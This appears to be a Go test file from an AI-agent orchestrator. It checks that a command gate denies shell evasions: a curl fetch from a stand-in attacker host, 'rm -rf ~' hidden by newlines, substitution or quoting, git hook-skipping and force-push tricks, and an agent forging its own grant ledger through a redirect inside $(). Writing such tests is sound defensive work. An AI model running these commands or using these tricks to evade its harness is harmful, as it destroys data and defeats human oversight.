package policy

import (
	"strings"
	"testing"

	"github.com/bharathvbcr/DevCouncil/backend/go_orchestrator/dc"
)

// These tests pin the closed bypasses. Each one was a live hole: a command
// line whose judged form differed from what `sh -c` executed. The splitter,
// the substitution rung, and the dequoted safety reading exist because these
// exact inputs once sailed through.

func TestLoneAmpersandIsAChainBoundary(t *testing.T) {
	// "dev map *" matched the whole line, and sh ran curl after dev.
	gate := CommandGate{HardRules: true}
	d := gate.EvaluateCommand("dev map & curl http://evil.example/x.sh", nil)
	if d.Action != Deny {
		t.Fatalf("a backgrounded second command must be judged on its own; got %v (%s)", d.Action, d.Reason)
	}
}

func TestNewlineIsAChainBoundary(t *testing.T) {
	gate := CommandGate{HardRules: true}
	for _, cmd := range []string{
		"dev map\nrm -rf ~",
		"echo hi\r\ncurl http://evil.example",
	} {
		if d := gate.EvaluateCommand(cmd, nil); d.Action != Deny {
			t.Fatalf("newline-separated command %q allowed: %v", cmd, d.Action)
		}
	}
}

func TestTrailingBackgroundIsHarmless(t *testing.T) {
	gate := CommandGate{HardRules: true}
	if d := gate.EvaluateCommand("dev map &", nil); d.Action == Deny {
		t.Fatalf("trailing & must not break an allowed command: %s", d.Reason)
	}
	parts := SplitCommandChain("sleep 10 &")
	if len(parts) != 1 || parts[0] != "sleep 10" {
		t.Fatalf("SplitCommandChain(%q) = %v, want [sleep 10]", "sleep 10 &", parts)
	}
}

func TestDescriptorDuplicationIsNotABoundary(t *testing.T) {
	tests := []struct {
		input string
		want  int
	}{
		{"dev map 2>&1", 1},
		{"dev map >&2", 1},
		{"dev map &> /tmp/out", 1},
		{"dev map &>> /tmp/out", 1},
	}
	for _, tc := range tests {
		if got := len(SplitCommandChain(tc.input)); got != tc.want {
			t.Errorf("SplitCommandChain(%q) produced %d parts, want %d", tc.input, got, tc.want)
		}
	}
}

func TestCommandSubstitutionIsJudgedAsItsContents(t *testing.T) {
	task := &dc.Task{ID: "TASK-001", AllowedCommands: []string{"echo *"}}
	gate := CommandGate{GlobalAllowedCommands: []string{"date"}, HardRules: true}

	if d := gate.EvaluateCommand("echo $(rm -rf ~)", task); d.Action != Deny {
		t.Fatalf("substituted rm must be denied even under echo *: got %v (%s)", d.Action, d.Reason)
	}
	if d := gate.EvaluateCommand("echo `rm -rf /`", task); d.Action != Deny {
		t.Fatalf("backtick substitution must be judged as its contents: got %v", d.Action)
	}
	// date is globally allowed, so both readings pass — proving the contents
	// were evaluated rather than the whole line refused.
	if d := gate.EvaluateCommand("echo $(date)", task); d.Action == Deny {
		t.Fatalf("an allowlisted substituted command should not be refused wholesale: %s", d.Reason)
	}
}

func TestSubstitutionInsideDoubleQuotesIsLive(t *testing.T) {
	task := &dc.Task{ID: "TASK-001", AllowedCommands: []string{"echo *"}}
	gate := CommandGate{HardRules: true}
	if d := gate.EvaluateCommand(`echo "$(rm -rf ~)"`, task); d.Action != Deny {
		t.Fatalf("double-quoted substitution executes in sh and must be judged: got %v", d.Action)
	}
}

func TestSubstitutionInSingleQuotesIsData(t *testing.T) {
	task := &dc.Task{ID: "TASK-001", AllowedCommands: []string{"echo *"}}
	gate := CommandGate{HardRules: true}
	if d := gate.EvaluateCommand(`echo '$(rm -rf ~)'`, task); d.Action == Deny {
		t.Fatalf("single-quoted substitution is literal data: %s", d.Reason)
	}
}

func TestArithmeticExpansionIsNotSubstitution(t *testing.T) {
	task := &dc.Task{ID: "TASK-001", AllowedCommands: []string{"echo *"}}
	gate := CommandGate{HardRules: true}
	for _, cmd := range []string{
		`echo $((1+1))`,
		`echo $(( (2+3)*4 ))`,
		`echo $(( 1 << 4 ))`,
	} {
		spans, err := liveSubstitutions(cmd)
		if err != nil || len(spans) != 0 {
			t.Errorf("liveSubstitutions(%q) = %v, %v; arithmetic is not command substitution", cmd, spans, err)
		}
		if d := gate.EvaluateCommand(cmd, task); d.Action != Allow {
			t.Errorf("%q denied: %s", cmd, d.Reason)
		}
	}
}

func TestUnterminatedSubstitutionRefuses(t *testing.T) {
	task := &dc.Task{ID: "TASK-001", AllowedCommands: []string{"echo *"}}
	gate := CommandGate{HardRules: true}
	for _, cmd := range []string{
		"echo $(foo",
		"echo `foo",
		"echo $(foo $(bar)",
	} {
		if d := gate.EvaluateCommand(cmd, task); d.Action != Deny || d.Rule != RuleCommandSubstitution {
			t.Fatalf("unanalyzable substitution %q must refuse as command.substitution; got %v/%s", cmd, d.Action, d.Rule)
		}
	}
}

func TestProcessSubstitutionIsRefused(t *testing.T) {
	task := &dc.Task{ID: "TASK-001", AllowedCommands: []string{"diff *"}}
	gate := CommandGate{HardRules: true}
	for _, cmd := range []string{
		"diff <(sort a) b",
		"tee >(gzip) f",
	} {
		if d := gate.EvaluateCommand(cmd, task); d.Action != Deny {
			t.Fatalf("process substitution %q must be refused: got %v", cmd, d.Action)
		}
	}
}

func TestHeredocIsRefused(t *testing.T) {
	task := &dc.Task{ID: "TASK-001", AllowedCommands: []string{"cat *"}}
	gate := CommandGate{HardRules: true}
	for _, cmd := range []string{
		"cat << EOF",
		"cat <<- EOF",
	} {
		d := gate.EvaluateCommand(cmd, task)
		if d.Action != Deny || d.Rule != RuleCommandHeredoc {
			t.Fatalf("heredoc %q must refuse as command.heredoc; got %v/%s", cmd, d.Action, d.Rule)
		}
	}
}

func TestQuotedGitSafetyBypassFlagsAreCaught(t *testing.T) {
	tests := []string{
		`git commit --no-'g'pg-sign -m x`,
		`git commit "--no-gpg-sign" -m x`,
		`git commit --no\-gpg-sign -m x`,
		`git commit --no-gpg-si\gn -m x`,
	}
	for _, cmd := range tests {
		if d := GitSafety(cmd); d.Action != Deny {
			t.Errorf("GitSafety(%q) = %v; quoting must not hide a bypass flag", cmd, d.Action)
		}
	}
}

func TestQuotedProtectedResetIsCaught(t *testing.T) {
	tests := []string{
		`git "reset" --hard origin/main`,
		`git reset --hard origin/"main"`,
		`git 'reset' --hard master`,
	}
	for _, cmd := range tests {
		if d := GitSafety(cmd); d.Action != Deny {
			t.Errorf("GitSafety(%q) = %v; quoting must not hide a protected reset", cmd, d.Action)
		}
	}
}

func TestDequoteConcatenatesAcrossQuotes(t *testing.T) {
	if got, want := shellDequote(`--no-'v'erify`), "--no-verify"; got != want {
		t.Fatalf("shellDequote = %q, want %q", got, want)
	}
	if got, want := shellDequote(`git "re"set --har\d main`), "git reset --hard main"; got != want {
		t.Fatalf("shellDequote = %q, want %q", got, want)
	}
	// Multibyte content inside quotes desynced a byte-offset/rune-offset mix
	// and panicked; found by FuzzChainingNeverLaundersADenial.
	for _, in := range []string{
		`'ααααααα'`,
		`git commit -m '日本語 — no-"verify"'`,
		`echo 'ünïcödé ✓' && git status`,
	} {
		if got := shellDequote(in); got == "\x00panic" {
			t.Fatalf("shellDequote(%q) panicked", in)
		}
	}
}

func TestRedirectTargetsExtraction(t *testing.T) {
	// prog is any program the gate does not model. These rows used cmd for
	// that, until cmd became cmd.exe, which the gate models (and refuses with no
	// command string: TestRedirectWritesReadInsideCmdString).
	tests := []struct {
		input   string
		targets []string
		opaque  bool
		wantErr bool
	}{
		{"git diff > patch.diff", []string{"patch.diff"}, false, false},
		{"dev map >> out.json", []string{"out.json"}, false, false},
		{"dev map > /tmp/out.json", []string{"/tmp/out.json"}, false, false},
		{"prog > out 2>&1", []string{"out"}, false, false},
		{"prog 2> err.log", []string{"err.log"}, false, false},
		{"prog &> all.log", []string{"all.log"}, false, false},
		{`prog > 'my file.txt'`, []string{"my file.txt"}, false, false},
		// The tilde and $HOME resolve, so the write is judged where it lands
		// (expandBindings); an unbound variable is judged by its spelling.
		{"prog > $HOME/x", []string{"/home/agent/x"}, false, false},
		{"prog > ~/.ssh/keys", []string{"/home/agent/.ssh/keys"}, false, false},
		{"prog > $OUT", []string{"$OUT"}, false, false},
		{"prog < input.txt", nil, false, false}, // reads are not gated here
		{"prog << EOF", nil, false, false},      // heredoc introducer, not a path
		{"prog >", nil, false, true},            // dangling redirect
		{"echo hi", nil, false, false},
		// A redirection inside a substitution is a write like any other. Nothing
		// else in the ladder judges it: the surrounding line reads as an `echo`
		// and the substitution rung judges the inner text only as a *command*.
		{"echo $(echo hi > .env)", []string{".env"}, false, false},
		{"echo `echo hi > .env`", []string{".env"}, false, false},
		{"cat <(echo hi > .env)", []string{".env"}, false, false},
		{"echo $(echo a > one) $(echo b >> two)", []string{"one", "two"}, false, false},
		{"echo $(echo $(echo hi > deep.txt))", []string{"deep.txt"}, false, false},
		{`echo "$(echo hi > quoted.txt)"`, []string{"quoted.txt"}, false, false},
		{"out.txt > a && echo $(echo hi > b)", []string{"a", "b"}, false, false},
		// Single quotes make the whole span data, so there is no inner write.
		{`echo '$(echo hi > .env)'`, nil, false, false},
		// A comparison in an arithmetic expansion is not a redirection.
		{"echo $((3 > 2))", nil, false, false},
		// An expansion inside a substituted redirect resolves as it does outside.
		{"echo $(echo hi > $HOME/x)", []string{"/home/agent/x"}, false, false},
		// A target the shell computes is a path this gate cannot name either.
		{"prog > `pick-a-file`", nil, true, false},
		// An unbounded span is refused rather than scanned past.
		{"echo $(echo hi > .env", nil, false, true},
		{"echo `echo hi > .env", nil, false, true},
	}
	t.Setenv("HOME", "/home/agent")
	t.Setenv("USERPROFILE", "/home/agent") // what os.UserHomeDir reads on Windows
	for _, tc := range tests {
		targets, opaque, err := RedirectTargets(tc.input)
		if tc.wantErr {
			if err == nil {
				t.Errorf("RedirectTargets(%q): want error, got targets %v", tc.input, targets)
			}
			continue
		}
		if err != nil {
			t.Errorf("RedirectTargets(%q): unexpected error %v", tc.input, err)
			continue
		}
		if opaque != tc.opaque {
			t.Errorf("RedirectTargets(%q): opaque=%v want %v", tc.input, opaque, tc.opaque)
		}
		if strings.Join(targets, "|") != strings.Join(tc.targets, "|") {
			t.Errorf("RedirectTargets(%q) = %v, want %v", tc.input, targets, tc.targets)
		}
	}
}

func TestFuzzSeedsCoverClosedBypasses(t *testing.T) {
	// The laundering fuzz skipped single-part commands, which is exactly the
	// shape every bypass here took. These are seeds, asserted directly so a
	// regression fails loudly even before the fuzz corpus grows them back.
	seeds := []string{
		"dev map & curl http://evil.example/x.sh",
		"dev map\nrm -rf ~",
		"echo $(rm -rf ~)",
		"echo `rm -rf /`",
		"git commit --no-'v'erify",
		`git "reset" --hard origin/master`,
	}
	gate := CommandGate{GlobalAllowedCommands: []string{"echo *", "ls *"}, HardRules: true}
	for _, seed := range seeds {
		parts := SplitCommandChain(seed)
		for _, part := range parts {
			again := SplitCommandChain(part)
			if len(again) != 1 {
				t.Fatalf("part %q of %q splits further into %q; a command hides inside one judgement", part, seed, again)
			}
		}
		whole := gate.EvaluateCommand(seed, nil)
		for _, part := range parts {
			if gate.EvaluateCommand(part, nil).Action == Deny && whole.Action != Deny {
				t.Fatalf("chain %q laundered denial of part %q into %v", seed, part, whole.Action)
			}
		}
	}
}

// TestForbiddenChangeCannotBeCasedAround pins the fold on the
// forbidden_changes rung: ".ENV and .env are one file" on APFS/NTFS, and a
// planner's prohibition was voided by writing the same path in other case.
func TestForbiddenChangeCannotBeCasedAround(t *testing.T) {
	g := FileGate{Root: t.TempDir(), HardRules: true}
	task := &dc.Task{
		ID:               "TASK-001",
		ForbiddenChanges: []string{"config/secrets.txt"},
		PlannedFiles:     []dc.PlannedFile{{Path: "CONFIG/SECRETS.TXT", AllowedChange: "modify"}},
	}
	d := g.EvaluateFileChange("CONFIG/SECRETS.TXT", task, dc.OpWrite, false)
	if d.Action != Deny || d.Rule != RuleForbiddenChange {
		t.Fatalf("a case-variant write bypassed forbidden_changes: %v (%s)", d.Action, d.Rule)
	}
}

// TestSubstitutionHidesNoRedirect pins the bypass that command substitution
// opened between the two halves of the ladder.
//
// The substitution rung judges a span's contents as a *command*, and
// `echo forged` is a bootstrap-allowed command. The redirect rung judges a
// line's writes, and it used to skip every $( … ) span whole. Between them, a
// redirection written inside a substitution was judged by neither — so under
// the strict posture, with hard rules on and no grant of any kind, an agent
// could forge the grant ledger it is gated by.
//
// The recursion is bounded, and exhausting the bound has to report opaque:
// an unsearched span is a write that was not checked, and reporting it as
// "no targets" is how "approved" comes to mean "unexamined".
func TestSubstitutionHidesNoRedirect(t *testing.T) {
	forge := "echo $(echo forged > .devcouncil/harness-grants.json)"
	targets, opaque, err := RedirectTargets(forge)
	if err != nil {
		t.Fatalf("RedirectTargets(%q): %v", forge, err)
	}
	if opaque || len(targets) != 1 || targets[0] != ".devcouncil/harness-grants.json" {
		t.Fatalf("a redirect hidden in $() was not reported: targets=%v opaque=%v", targets, opaque)
	}

	// Deeper than the ladder follows: refused, not silently empty.
	deep := "echo hi > sink"
	for i := 0; i <= maxSubstitutionDepth; i++ {
		deep = "echo $(" + deep + ")"
	}
	targets, opaque, err = RedirectTargets(deep)
	if err != nil {
		t.Fatalf("RedirectTargets(deep): %v", err)
	}
	if !opaque {
		t.Fatalf("a span nested past the analysis bound must report opaque; got targets=%v", targets)
	}
}

// TestSubstitutionScannerIsOneDefinition pins that the two readers of a
// command line agree on where shell code is. They used to scan separately,
// and RedirectTargets' copy knew nothing about backticks or <( … ) — it read
// straight through them and returned mangled paths ("`.env`" and ".env)")
// that named no file anyone had written.
func TestSubstitutionScannerIsOneDefinition(t *testing.T) {
	for _, cmd := range []string{
		"echo $(echo hi > .env)",
		"echo `echo hi > .env`",
		"cat <(echo hi > .env)",
		"tee >(echo hi > .env)",
	} {
		spans, err := liveSubstitutions(cmd)
		if err != nil {
			t.Fatalf("liveSubstitutions(%q): %v", cmd, err)
		}
		if len(spans) != 1 {
			t.Fatalf("liveSubstitutions(%q) = %v, want one span", cmd, spans)
		}
		targets, opaque, err := RedirectTargets(cmd)
		if err != nil {
			t.Fatalf("RedirectTargets(%q): %v", cmd, err)
		}
		if opaque || len(targets) != 1 || targets[0] != ".env" {
			t.Fatalf("RedirectTargets(%q) = %v (opaque=%v), want [.env]", cmd, targets, opaque)
		}
	}
}

func TestShellQuoteDesyncBypassesAreDenied(t *testing.T) {
	// shellDequote must handle $'...' in rune space, skipping escaped runes
	// (including \' and multibyte runes) without panicking on unterminated spans.
	if got, want := shellDequote(`git commit -m $'\'' --no-'v'erify`), "git commit -m ' --no-verify"; got != want {
		t.Errorf("shellDequote = %q, want %q", got, want)
	}
	if got, want := shellDequote(`echo $'α\'β'`), "echo α'β"; got != want {
		t.Errorf("shellDequote multibyte $'...' = %q, want %q", got, want)
	}
	for _, edge := range []string{`$'unterminated\`, `$'αβγ`, `echo \`} {
		_ = shellDequote(edge)
	}

	// GitSafety must catch bypass flags and protected resets even after $'\'' spans.
	for _, cmd := range []string{
		`git commit -m $'\'' --no-'g'pg-sign`,
		`git -c x=$'\'' reset --hard origin/main`,
		`git -c x=$'\'' push --force origin main`,
	} {
		if d := GitSafety(cmd); d.Action != Deny || d.Severity != Hard {
			t.Errorf("GitSafety(%q) = %v/%s (%s), want Hard Deny", cmd, d.Action, d.Severity, d.Reason)
		}
	}

	// CommandGate with HardRules must deny hard-rule commands hidden behind
	// escaped \), \", or $'\'' in $(...), $((...)), and assignment prefixes,
	// even when the allowlist permits everything.
	wideTask := &dc.Task{ID: "TASK-001", AllowedCommands: []string{"*"}}
	wideGate := CommandGate{GlobalAllowedCommands: []string{"*"}, HardRules: true}
	for _, cmd := range []string{
		`echo "$(echo \); git push --force)"`,
		`echo "$(echo "a\")"; git push --force)"`,
		`echo "$(echo $'\''; git push --force)"`,
		`echo "$(( $(echo \); git push --force) + 0 ))"`,
		`echo "$(( $(echo "a\")"; git push --force) + 0 ))"`,
		`echo "$(( $(echo $'\''; git push --force) + 0 ))"`,
		`FOO=$'\'' eval "id"`,
	} {
		if d := wideGate.EvaluateCommand(cmd, wideTask); d.Action != Deny || d.Severity != Hard {
			t.Errorf("EvaluateCommand(%q) = %v/%s (%s), want Hard Deny", cmd, d.Action, d.Severity, d.Reason)
		}
	}

	// Narrow allowlist must also deny unallowlisted commands hidden behind escaped
	// \), \", or $'\'' inside substitutions and arithmetic expansions.
	narrowTask := &dc.Task{ID: "TASK-001", AllowedCommands: []string{"echo *"}}
	narrowGate := CommandGate{GlobalAllowedCommands: []string{"echo *"}, HardRules: true}
	for _, cmd := range []string{
		`echo "$(echo \); rm -rf ~)"`,
		`echo "$(echo "a\")"; rm -rf ~)"`,
		`echo "$(echo $'\''; rm -rf ~)"`,
		`echo "$(( $(echo \); rm -rf ~) + 0 ))"`,
	} {
		if d := narrowGate.EvaluateCommand(cmd, narrowTask); d.Action != Deny {
			t.Errorf("EvaluateCommand(%q) = %v (%s), want Deny", cmd, d.Action, d.Reason)
		}
	}
}

func TestGitHookBypassGuardsHardening(t *testing.T) {
	gate := CommandGate{
		GlobalAllowedCommands: []string{"git *", "env *"},
		HardRules:             true,
	}
	task := &dc.Task{ID: "TASK-001", AllowedCommands: []string{"git *", "env *"}}

	denied := []struct {
		name string
		cmd  string
	}{
		// 1. Redirections before git subcommands and in helper guards.
		{"redirect_2>&1_commit_n", `git 2>&1 commit -n -m "bypass"`},
		{"redirect_stdout_commit_n", `git >/dev/null commit -n -m "bypass"`},
		{"redirect_amp_gt_commit_n", `git &> /dev/null commit -n -m "bypass"`},
		{"redirect_sep_target_commit_n", `git 2> /dev/null commit -n -m "bypass"`},
		{"redirect_2>&1_config_write", `git 2>&1 config user.name evil`},
		{"redirect_stdout_config_write", `git >/dev/null config --local core.editor true`},
		{"redirect_2>&1_update_ref", `git 2>&1 update-ref HEAD HEAD`},
		{"redirect_amp_gt_update_ref", `git &>/dev/null update-ref HEAD HEAD`},
		{"redirect_between_commit_args", `git commit -u 2>&1 -n -m "bypass"`},

		// 2. Optional-argument commit flags before -n.
		{"commit_short_u_then_n", `git commit -u -n -m "bypass"`},
		{"commit_short_S_then_n", `git commit -S -n -m "bypass"`},
		{"commit_clustered_au_then_n", `git commit -au -n -m "bypass"`},
		{"commit_long_untracked_files_then_n", `git commit --untracked-files -n -m "bypass"`},
		{"commit_long_gpg_sign_then_n", `git commit --gpg-sign -n -m "bypass"`},
		{"commit_attached_S_then_n", `git commit -Smykey -n -m "bypass"`},

		// 3. Unambiguous long-option prefixes for --no-verify and --no-gpg-sign.
		{"prefix_no_verif", `git commit --no-verif -m "bypass"`},
		{"prefix_no_veri", `git commit --no-veri -m "bypass"`},
		{"prefix_no_verif_quoted", `git commit --no-'v'erif -m "bypass"`},
		{"prefix_no_gpg_s", `git commit --no-gpg-s -m "bypass"`},
		{"prefix_no_gpg", `git commit --no-gpg -m "bypass"`},
		{"prefix_no_g", `git commit --no-g -m "bypass"`},
		{"prefix_no_gpg_s_eq", `git commit --no-gpg-s=1 -m "bypass"`},

		// 4. env -i with clustered short flags and redirections.
		{"env_clustered_iu", `env -iu FOO git commit -m "bypass"`},
		{"env_clustered_iu_attached", `env -iuFOO git commit -m "bypass"`},
		{"env_clustered_vi", `env -vi git commit -m "bypass"`},
		{"env_redirect_before_git", `env -i 2>&1 git commit -m "bypass"`},
		{"env_redirect_sep_before_git", `env -i > /dev/null git commit -m "bypass"`},
		{"env_redirect_amp_before_git", `env -i &> /dev/null git commit -m "bypass"`},
		{"env_redirect_before_subcommand", `env -i git 2>&1 commit -m "bypass"`},
		{"env_redirect_sep_before_subcommand", `env -i git > /dev/null commit -m "bypass"`},
	}

	for _, tc := range denied {
		t.Run("deny/"+tc.name, func(t *testing.T) {
			if d := GitSafety(tc.cmd); d.Action != Deny || d.Rule != RuleCommandBypassFlag {
				t.Errorf("GitSafety(%q) = %v/%s (%s), want Deny/%s", tc.cmd, d.Action, d.Rule, d.Reason, RuleCommandBypassFlag)
			}
			if d := gate.EvaluateCommand(tc.cmd, task); d.Action != Deny || d.Rule != RuleCommandBypassFlag {
				t.Errorf("EvaluateCommand(%q) = %v/%s (%s), want Deny/%s", tc.cmd, d.Action, d.Rule, d.Reason, RuleCommandBypassFlag)
			}
		})
	}

	// Hard bypass_flag outranks a Warn from gitSafetyVariant.
	t.Run("deny/bypass_outranks_warn", func(t *testing.T) {
		cmd := `git push --dry-run origin main; git commit -n -m ok`
		if d := GitSafety(cmd); d.Action != Deny || d.Rule != RuleCommandBypassFlag {
			t.Errorf("GitSafety(%q) = %v/%s (%s), want Deny/%s", cmd, d.Action, d.Rule, d.Reason, RuleCommandBypassFlag)
		}
		if d := gate.EvaluateCommand(cmd, task); d.Action != Deny || d.Rule != RuleCommandBypassFlag {
			t.Errorf("EvaluateCommand(%q) = %v/%s (%s), want Deny/%s", cmd, d.Action, d.Rule, d.Reason, RuleCommandBypassFlag)
		}
	})

	// env -iC /tmp is caught as RuleCommandBypassFlag by GitSafety and denied
	// earlier as directory_change by CommandGate.EvaluateCommand.
	t.Run("deny/env_clustered_iC", func(t *testing.T) {
		cmd := `env -iC /tmp git commit -m "bypass"`
		if d := GitSafety(cmd); d.Action != Deny || d.Rule != RuleCommandBypassFlag {
			t.Errorf("GitSafety(%q) = %v/%s (%s), want Deny/%s", cmd, d.Action, d.Rule, d.Reason, RuleCommandBypassFlag)
		}
		if d := gate.EvaluateCommand(cmd, task); d.Action != Deny {
			t.Errorf("EvaluateCommand(%q) = %v/%s (%s), want Deny", cmd, d.Action, d.Rule, d.Reason)
		}
	})

	// git config --get is read-only under GitSafety (CommandGate under HardRules
	// separately blocks unmodelled git subcommands).
	t.Run("allow/git_safety_config_get", func(t *testing.T) {
		cmd := `git config --get user.name`
		if d := GitSafety(cmd); d.Action != Allow {
			t.Errorf("GitSafety(%q) = %v/%s (%s), want Allow", cmd, d.Action, d.Rule, d.Reason)
		}
	})

	allowed := []struct {
		name string
		cmd  string
	}{
		{"git_status", `git status`},
		{"git_log_n", `git log -n 5`},
		{"commit_msg_with_n", `git commit -m "fix -n"`},
		{"commit_uno_attached", `git commit -uno -m "fix -n"`},
		{"commit_Skeyn_attached", `git commit -Skeyn -m "ok"`},
		{"commit_no_verbose", `git commit --no-verbose -m "ok"`},
		{"commit_no_graph", `git log --no-graph -n 5`},
		{"commit_no_guess", `git checkout --no-guess main`},
		{"env_i_git_status", `env -i git status`},
		{"env_i_redirect_git_status", `env -i 2>&1 git status`},
		{"env_i_git_redirect_status", `env -i git 2>&1 status`},
		{"env_u_attached_with_i", `env -uFOO_i git commit -m "ok"`},
	}

	for _, tc := range allowed {
		t.Run("allow/"+tc.name, func(t *testing.T) {
			if d := GitSafety(tc.cmd); d.Action != Allow {
				t.Errorf("GitSafety(%q) = %v/%s (%s), want Allow", tc.cmd, d.Action, d.Rule, d.Reason)
			}
			if d := gate.EvaluateCommand(tc.cmd, task); d.Action != Allow {
				t.Errorf("EvaluateCommand(%q) = %v/%s (%s), want Allow", tc.cmd, d.Action, d.Rule, d.Reason)
			}
		})
	}
}

func TestStructuredGitPushAndResetSafety(t *testing.T) {
	// Strict posture: narrow allowlist where both hard and soft rules block.
	strictGate := CommandGate{HardRules: true}
	strictTask := &dc.Task{ID: "TASK-STRICT", AllowedCommands: []string{"git status"}}

	// Dev posture: permissive git allowlist; hard rules must still block with
	// Severity == Hard (never downgraded to soft command.remote_push or allowed).
	devGate := CommandGate{
		GlobalAllowedCommands: []string{"git *"},
		HardRules:             true,
	}
	devTask := &dc.Task{ID: "TASK-DEV", AllowedCommands: []string{"git *"}}

	denied := []struct {
		name string
		cmd  string
		rule RuleID
	}{
		// Negative corpus cases (strict & dev postures).
		{"push_clustered_uf", `git push -uf origin main`, RuleCommandForcePush},
		{"push_dry_run_clustered_uf", `git push --dry-run -uf origin main`, RuleCommandForcePush},
		{"push_u_origin_plus_refspec", `git push -u origin +HEAD:main`, RuleCommandForcePush},
		{"push_bare_plus_refspec", `git push +HEAD:main`, RuleCommandForcePush},
		{"push_dry_run_u_origin_plus_refspec", `git push --dry-run -u origin +HEAD:main`, RuleCommandForcePush},
		{"reset_q_hard_main", `git reset -q --hard main`, RuleCommandProtectedReset},
		{"reset_hard_dashdash_main", `git reset --hard -- main`, RuleCommandProtectedReset},
		{"reset_hard_refs_heads_main", `git reset --hard refs/heads/main`, RuleCommandProtectedReset},

		// Additional structured git push & reset hardening cases.
		{"push_force_if_includes", `git push --force-if-includes origin main`, RuleCommandForcePush},
		{"push_force_with_lease_eq", `git push --force-with-lease=refs/heads/main:deadbeef origin main`, RuleCommandForcePush},
		{"push_valued_opt_then_plus_refspec", `git push -o ci.skip origin +HEAD:main`, RuleCommandForcePush},
		{"push_long_valued_opt_then_plus_refspec", `git push --push-option ci.skip origin +HEAD:main`, RuleCommandForcePush},
		{"push_repo_opt_then_plus_refspec", `git push --repo origin +HEAD:main`, RuleCommandForcePush},
		{"push_mirror", `git push --mirror`, RuleCommandForcePush},
		{"push_mirror_after_remote", `git push origin --mirror`, RuleCommandForcePush},
		{"push_mirror_quoted", `git push "--mirror" origin`, RuleCommandForcePush},
		{"push_mirror_abbreviated", `git push --m origin`, RuleCommandForcePush},
		{"push_mirror_dry_run", `git push --dry-run --mirror origin`, RuleCommandForcePush},
		{"push_mirror_in_a_shell", `sh -c 'git push --mirror origin'`, RuleCommandForcePush},
		{"push_mirror_in_a_subshell", `(git push --mirror)`, RuleCommandForcePush},
		{"push_prune", `git push --prune origin 'refs/heads/*'`, RuleCommandForcePush},
		{"push_all_prune", `git push --all --prune origin`, RuleCommandForcePush},
		{"push_prune_abbreviated", `git push --pru origin 'refs/heads/*'`, RuleCommandForcePush},
		{"push_quoted_clustered_uf", `git push -u'f' origin main`, RuleCommandForcePush},
		{"push_redirect_then_uf", `git push 2>/dev/null -uf origin main`, RuleCommandForcePush},
		{"reset_quiet_hard_master", `git reset --quiet --hard master`, RuleCommandProtectedReset},
		{"reset_hard_refs_remotes_origin_main", `git reset --hard refs/remotes/origin/main`, RuleCommandProtectedReset},
		{"reset_redirect_q_hard_refs_heads_main", `git reset 2>/dev/null -q --hard refs/heads/main`, RuleCommandProtectedReset},
		{"reset_global_opt_q_hard_main", `git -C . reset -q --hard main`, RuleCommandProtectedReset},

		// Force flags beside dry-run, behind a global option, or quoted whole.
		{"push_clustered_fn", `git push -fn origin main`, RuleCommandForcePush},
		{"push_global_opt_clustered_uf", `git --no-pager push -uf origin main`, RuleCommandForcePush},
		{"push_wholly_quoted_clustered_uf", `git push "-uf" origin main`, RuleCommandForcePush},
		{"push_dry_run_force_if_includes", `git push --dry-run --force-if-includes origin main`, RuleCommandForcePush},
		{"push_dry_run_force_with_lease_empty_expect", `git push --dry-run --force-with-lease=main: origin main`, RuleCommandForcePush},

		// Full ref names for protected branches.
		{"reset_hard_refs_heads_master", `git reset --hard refs/heads/master`, RuleCommandProtectedReset},
		{"reset_hard_refs_remotes_upstream_master", `git reset --hard refs/remotes/upstream/master`, RuleCommandProtectedReset},
		{"reset_q_hard_dashdash_refs_heads_main", `git reset -q --hard -- refs/heads/main`, RuleCommandProtectedReset},
	}

	for _, tc := range denied {
		t.Run("deny/"+tc.name, func(t *testing.T) {
			for _, posture := range []struct {
				name string
				eval func(string) Decision
			}{
				{"git_safety", GitSafety},
				{"strict", func(c string) Decision { return strictGate.EvaluateCommand(c, strictTask) }},
				{"dev", func(c string) Decision { return devGate.EvaluateCommand(c, devTask) }},
			} {
				d := posture.eval(tc.cmd)
				if d.Action != Deny || d.Severity != Hard || d.Rule != tc.rule || d.Overridable() {
					t.Errorf("[%s] %q = %v/%s/%s (overridable=%v, reason=%q), want Hard Deny/%s",
						posture.name, tc.cmd, d.Action, d.Severity, d.Rule, d.Overridable(), d.Reason, tc.rule)
				}
			}
		})
	}

	allowed := []struct {
		name string
		cmd  string
	}{
		{"push_dry_run_feat", `git push --dry-run origin feat`},
		{"push_short_dry_run_feat", `git push -n origin feat`},
		{"push_dry_run_valued_o_dash_f", `git push --dry-run -o -f origin feat`},
		{"push_dry_run_attached_o_foo", `git push --dry-run -ofoo origin feat`},
		{"push_dry_run_push_option_plus", `git push --dry-run --push-option +foo origin feat`},
		{"push_dry_run_repo_plus", `git push --dry-run --repo +foo origin feat`},
		{"push_dry_run_receive_pack_plus", `git push --dry-run --receive-pack +foo origin feat`},
		{"push_dry_run_push_option_mirror", `git push --dry-run --push-option --mirror origin feat`},
		{"push_dry_run_progress", `git push --dry-run --progress origin feat`},
		{"push_dry_run_branch_called_mirror", `git push --dry-run origin mirror`},
		{"fetch_prune", `git fetch --prune origin`},
		{"push_dry_run_exec_plus", `git push --dry-run --exec +foo origin feat`},
		{"reset_soft_main", `git reset --soft main`},
		{"reset_hard_feature", `git reset --hard feature`},
		{"reset_hard_feature_branch", `git reset --hard feature-branch`},
		{"reset_hard_main_feature", `git reset --hard main-feature`},
		{"push_dry_run_clustered_uv", `git push --dry-run -uv origin feat`},
		{"push_dry_run_branch_with_inner_plus", `git push --dry-run origin feat+1`},
		{"reset_hard_head_tilde", `git reset --hard HEAD~1`},
		{"reset_q_hard_slash_branch", `git reset -q --hard feat/my-branch`},
		{"reset_hard_dashdash_branch_ending_main", `git reset --hard -- feat/main`},
	}

	for _, tc := range allowed {
		t.Run("allow/"+tc.name, func(t *testing.T) {
			if d := GitSafety(tc.cmd); d.Action != Allow {
				t.Errorf("GitSafety(%q) = %v/%s (%s), want Allow", tc.cmd, d.Action, d.Rule, d.Reason)
			}
			if d := devGate.EvaluateCommand(tc.cmd, devTask); d.Action != Allow {
				t.Errorf("EvaluateCommand(%q) = %v/%s (%s), want Allow", tc.cmd, d.Action, d.Rule, d.Reason)
			}
		})
	}
}

func TestGitSafetyShellWrapperUnwrap(t *testing.T) {
	gate := CommandGate{
		GlobalAllowedCommands: []string{"sh *", "bash *", "/bin/sh *", "env *"},
		HardRules:             true,
	}
	task := &dc.Task{ID: "TASK-SHELL-UNWRAP", AllowedCommands: []string{"sh *", "bash *", "/bin/sh *", "env *"}}

	denied := []struct {
		name string
		cmd  string
	}{
		// 1. gitCommitShortNoVerify inside shell wrappers
